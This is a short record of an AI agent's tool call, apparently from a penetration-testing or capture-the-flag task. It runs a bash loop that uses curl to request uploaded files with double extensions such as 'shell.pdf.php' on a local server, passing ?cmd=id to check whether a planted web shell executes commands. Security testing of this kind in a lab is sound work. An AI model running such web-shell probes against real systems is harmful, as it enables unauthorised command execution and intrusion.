# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"for f in 'shell.pdf.php' '.shell.php.pdf'; do\n  code=$(curl -s -o /tmp/r7.txt -w '%{http_code}' \"http://127.0.0.1:32827/uploaded_invoices/$f?cmd=id\")\n  echo \"$f =\u003e $code $(head -c 200 /tmp/r7.txt | tr '\\n' ' ')\"\ndone","timeout":60},"identifier":"test_shell_pdf_php_exec"}
```

